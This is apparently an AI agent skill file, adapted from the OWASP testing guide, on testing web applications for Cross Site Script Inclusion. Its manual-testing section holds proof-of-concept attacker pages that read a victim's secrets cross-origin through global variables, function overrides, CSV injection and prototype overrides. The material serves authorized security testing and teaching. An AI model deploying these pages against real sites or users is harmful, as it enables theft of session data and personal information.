---
name: cross-site-script-inclusion
description: "Testing for Cross Site Script Inclusion (WSTG-CLNT-12; WSTG 4.2 WSTG-CLNT-13): attack surface, manual and automated testing, response analysis, verification, false positives and remediation. Use during authorized web application security assessments."
---

# Cross Site Script Inclusion

> Part of **[15 Client-side](../SKILL.md)**. Authorized testing only — read the [rules of engagement](../../../CLAUDE.md) first.

## 1. Objective

- Locate sensitive data across the system.
- Assess the leakage of sensitive data through various techniques.

## 2. WSTG References

- **WSTG (latest):** WSTG-CLNT-12 — https://wstg.owasp.org/latest/15-Client-side/12-Cross_Site_Script_Inclusion/
- **WSTG 4.2:** WSTG-CLNT-13 — Testing for Cross Site Script Inclusion
- **Checklist:** [master WSTG checklist](../../../checklists/wstg-checklist.md)
- **4.2 ID map:** [dev ↔ 4.2 mapping](../../../references/wstg-4.2-mapping.md)
- **Report template:** [vulnerability finding](../../../templates/finding.md)

## 3. Technical Background

Cross Site Script Inclusion (XSSI) vulnerability allows sensitive data leakage across-origin or cross-domain boundaries. Sensitive data could include authentication-related data (such as login states, cookies, auth tokens, and session IDs) or user's personal or sensitive personal data (such as email addresses, phone numbers, credit card details, and social security numbers). XSSI is a client-side attack similar to Cross Site Request Forgery (CSRF) but has a different purpose. Where CSRF uses the authenticated user context to execute certain state-changing actions inside a victim’s page (for example, transferring money to the attacker's account, modifying privileges, or resetting a password), XSSI instead uses JavaScript on the client-side to leak sensitive data from authenticated sessions.

By default, websites are only allowed to access data if they are from the same origin. This is a key application security principle and governed by the same-origin policy (defined by [RFC 6454](https://datatracker.ietf.org/doc/html/rfc6454)). An origin is defined as the combination of URI scheme (HTTP or HTTPS), hostname, and port number. However, this policy is not applicable for HTML `<script>` tag inclusions. This exception is necessary, as without it websites would not be able to consume third party services, perform traffic analysis, or use advertisement platforms.

When the browser opens a website with `<script>` tags, the resources are fetched from the cross-origin domain. The resources then run in the same context as the including site or browser, which presents the opportunity to leak sensitive data. In most cases, this is achieved using JavaScript, however, the script source doesn't have to be a JavaScript file with type `text/javascript` or `.js` extension.

Historical browser vulnerabilities (such as in IE9/10) allowed data leakage via detailed runtime error messages. This technique is no longer representative of modern browser behavior. By setting the charset attribute of the `<script>` tag, an attacker or tester can enforce UTF-16 encoding, allowing data leakage for other data formats (e.g. JSON) in some cases. For more on these attacks, see [Identifier based XSSI attacks](https://www.mbsd.jp/Whitepaper/xssi.pdf).

## 4. Attack Surface

- Any data that flows into the DOM, scripts, URLs, storage, messages or cross-origin channels.
- Sources (URL, `postMessage`, storage, referrer) and sinks (`innerHTML`, `eval`, redirects).
- CORS, framing, WebSockets, service workers and browser storage.

## 5. Prerequisites

- A modern browser with DevTools, a proxy, and the ability to craft malicious pages for cross-origin/framing tests.
- Understanding of the app's client-side routing and JS.

## 6. Testing Methodology

1. Confirm scope and authorization (see the rules of engagement).
2. Map the attack surface for this test (§4).
3. Test manually, one variable at a time (§7).
4. Extend coverage with tooling (§8).
5. Verify and remove false positives (§11–12).
6. Assess impact and report with evidence (§15).

## 7. Manual Testing

### SameSite Cookie Considerations

The examples below rely on the browser attaching the victim's authentication cookie to a cross-site `<script src="...">` request - a subresource load, not a top-level navigation. Per the [`SameSite`](https://wstg.owasp.org/latest/15-Client-side/10-Session_Management/02-Cookies_Attributes/#samesite-attribute) behavior described in the Cookie Attributes section, `Lax` cookies are not sent on subresource requests, so by default these PoCs won't leak data in a browser that defaults to `Lax` (Chromium-based browsers, since 2020) unless the session cookie explicitly sets `SameSite=None; Secure`.

This doesn't mean the underlying vulnerability is fixed - only that reproducing it now depends on the cookie's `SameSite` configuration and the browser under test. Check the `Set-Cookie` header directly. Retesting in Firefox or Safari won't help if a PoC doesn't fire: a `<script src="...">` load from another site is a third-party request, and by default Firefox partitions and Safari blocks third-party cookies, so the session cookie isn't sent.

### Collect Data Using Authenticated and Unauthenticated User Sessions

Identify which endpoints are responsible for sending sensitive data, what parameters are required, and identify all relevant dynamically and statically generated JavaScript responses using authenticated user sessions. Pay special attention to sensitive data sent using [JSONP](https://en.wikipedia.org/wiki/JSONP). To find dynamically generated JavaScript responses, generate authenticated and unauthenticated requests, then compare them. If they're different, it means the response is dynamic; otherwise it's static. To simplify this task, a tool such as [Veit Hailperin's Burp proxy plugin](https://github.com/luh2/DetectDynamicJS) can be used. Make sure to check other file types in addition to JavaScript; XSSI is not limited to JavaScript files alone.

### Determine Whether the Sensitive Data Can Be Leaked Using JavaScript

Testers should analyze code for the following vehicles for data leakage via XSSI vulnerabilities:

1. Global variables
2. Global function parameters
3. CSV (Comma Separated Values) with quotations theft
4. Prototype chaining using `this`

### 1. Sensitive Data Leakage via Global Variables

An API key is stored in a JavaScript file with the URI `https://victim.com/internal/api.js` on the victim's website, `victim.com`, which is only accessible to authenticated users. An attacker configures a website, `attackingwebsite.com`, and uses the `<script>` tag to refer to the JavaScript file.

Here are the contents of `https://victim.com/internal/api.js`:

```javascript
(function() {
  window.secret = "supersecretUserAPIkey";
})();
```

The attack site, `attackingwebsite.com`, has an `index.html` with the following code:

```html
<!DOCTYPE html>
<html>
  <head>
    <title>Leaking data via global variables</title>
  </head>
  <body>
    <h1>Leaking data via global variables</h1>
    <script src="https://victim.com/internal/api.js"></script>
    <div id="result">
    </div>
    <script>
      var div = document.getElementById("result");
      div.innerHTML = "Your secret data <b>" + window.secret + "</b>";
    </script>
  </body>
</html>
```

In this example, a victim is authenticated with `victim.com`. An attacker lures the victim to `attackingwebsite.com` through social engineering or phishing emails. The victim's browser then fetches `api.js`, resulting in the sensitive data being leaked via the global JavaScript variable and displayed using `innerHTML`.

### 2. Sensitive Data Leakage via Global Function Parameters

This example is similar to the previous one, except in this case `attackingwebsite.com` uses a global JavaScript function to extract the sensitive data by overwriting the victim's global JavaScript function.

Here are the contents of `https://victim.com/internal/api.js`:

```javascript
(function() {
  var secret = "supersecretAPIkey";
  window.globalFunction(secret);
})();
```

The attack site, `attackingwebsite.com`, has an `index.html` with the following code:

```html
<!DOCTYPE html>
<html>
  <head>
    <title>Leaking data via global function parameters</title>
  </head>
  <body>
    <div id="result">
    </div>
    <script>
      function globalFunction(param) {
        var div = document.getElementById("result");
        div.innerHTML = "Your secret data: <b>" + param + "</b>";
      }
    </script>
    <script src="https://victim.com/internal/api.js"></script>
  </body>
</html>
```

There are other XSSI vulnerabilities that can result in sensitive data leakage either via JavaScript prototype chains or global function calls. For more on these attacks, see [The Unexpected Dangers of Dynamic JavaScript](https://www.usenix.org/system/files/conference/usenixsecurity15/sec15-paper-lekies.pdf).

### 3. Sensitive Data Leakage via CSV with Quotations Theft

To leak data the attacker/tester has to be able to inject JavaScript code into the CSV data. The following example code is an excerpt from Takeshi Terada's [Identifier based XSSI attacks](https://www.mbsd.jp/Whitepaper/xssi.pdf) whitepaper.

```text
HTTP/1.1 200 OK
Content-Type: text/csv
Content-Disposition: attachment; filename="a.csv"
Content-Length: xxxx

1,"___","aaa@a.example","03-0000-0001"
2,"foo","bbb@b.example","03-0000-0002"
...
98,"bar","yyy@example.net","03-0000-0088"
99,"___","zzz@example.com","03-0000-0099"
```

In this example, using the `___` columns as injection points and inserting JavaScript strings in their place has the following result.

```text
1,"\"",$$$=function(){/*","aaa@a.example","03-0000-0001"
2,"foo","bbb@b.example","03-0000-0002"
...
98,"bar","yyy@example.net","03-0000-0088"
99,"*/}//","zzz@example.com","03-0000-0099"
```

[Jeremiah Grossman wrote about a similar vulnerability in Gmail](https://blog.jeremiahgrossman.com/2006/01/advanced-web-attack-techniques-using.html) in 2006 that allowed the extraction of user contacts in JSON. In this case, the data was received from Gmail and parsed by the browser JavaScript engine using an unreferenced Array constructor to leak the data. An attacker could access this Array with the sensitive data by defining and overwriting the internal Array constructor like this:

```html
<!DOCTYPE html>
<html>
  <head>
    <title>Leaking gmail contacts via JSON </title>
  </head>
  <body>
    <script>
      function Array() {
        // steal data
      }
    </script>
    <script src="https://mail.google.com/mail/?_url_scrubbed_"></script>
  </body>
</html>
```

This exact technique no longer works. Since ECMAScript 5, array and object literals don't call a redefined global `Array` or `Object` constructor, and a JSON response served with `X-Content-Type-Options: nosniff` is refused as a script. It's kept here for background: the same idea still applies when a cross-origin script calls a function or method the attacker can override, as in the prototype chaining case below.

### 4. Sensitive Data Leakage via Prototype Chaining Using `this`

In JavaScript, the `this` keyword is dynamically scoped. This means if a function is called upon an object, `this` will point to this object even though the called function might not belong to the object itself. This behavior can be used to leak data. In the following example from [Sebastian Lekies' demonstration page](https://web.archive.org/web/20210107144812/http://sebastian-lekies.de/leak/), the sensitive data is stored in an Array. An attacker can override `Array.prototype.forEach` with an attacker-controlled function. If some code calls the `forEach` function on an array instance that contains sensitive values, the attacker-controlled function will be invoked with `this` pointing to the object that contains the sensitive data.

Here is an excerpt of a JavaScript file containing sensitive data, `javascript.js`:

```javascript
...
(function() {
  var secret = ["578a8c7c0d8f34f5", "345a8b7c9d8e34f5"];

  secret.forEach(function(element) {
    // do something here
  });  
})();
...
```

The sensitive data can be leaked with the following JavaScript code:

```html
...
 <div id="result">

    </div>
    <script>
      Array.prototype.forEach = function(callback) {
        var resultString = "Your secret values are: <b>";
        for (var i = 0, length = this.length; i < length; i++) {
          if (i > 0) {
            resultString += ", ";
          }
          resultString += this[i];
        }
        resultString += "</b>";
        var div = document.getElementById("result");
        div.innerHTML = resultString;
      };
    </script>
    <script src="https://victim.com/..../javascript.js"></script>
...
```

## 8. Automated Testing

No test-specific tooling is mandated by WSTG. Supporting tools for this area: Browser DevTools, Burp (DOM Invader for DOM XSS), `nuclei`, and manual PoC pages. Always confirm automated results manually.

## 9. Practical Examples

Concrete requests, responses and payloads are shown inline in the Manual Testing section above.

## 10. Response Analysis

- Trace the source-to-sink flow in DevTools; a reflected value is only a finding if it reaches a dangerous sink.
- For CORS/framing, read the actual response headers the browser enforces on.

## 11. Vulnerability Verification

- Demonstrate execution/impact in a real browser (alert/benign PoC, or data read cross-origin).
- Keep PoCs benign and self-contained; do not target real users.

## 12. False Positives

- Reflected input that is HTML-encoded or lands in a safe sink is not XSS.
- A permissive CORS header on a resource with no credentials/secrets may be harmless.

## 13. Common Mistakes

- Testing XSS payloads against other users' stored content on production.
- Assuming a sink is dangerous without confirming the framework doesn't sanitize it.

## 14. Remediation

Remove the root cause for this class of issue (validate, encode, authorize or configure correctly as appropriate) and retest. See the WSTG page above and the [OWASP Cheat Sheet Series](https://cheatsheetseries.owasp.org/).

## 15. Reporting

- **Suggested title:** Cross Site Script Inclusion in `<endpoint / parameter>`
- **Severity:** Stored/DOM XSS and cross-origin data theft are typically High; framing/redirects Low-Medium.
- **Evidence:** the request/response or tool output that proves the issue, exact steps to reproduce, affected URLs/parameters, and demonstrated impact.
- **Mappings:** WSTG-CLNT-12 / WSTG 4.2 WSTG-CLNT-13; add CWE and OWASP Top 10 where applicable.
- Use the [vulnerability finding template](../../../templates/finding.md).

## 16. Further Reading

- WSTG page: https://wstg.owasp.org/latest/15-Client-side/12-Cross_Site_Script_Inclusion/
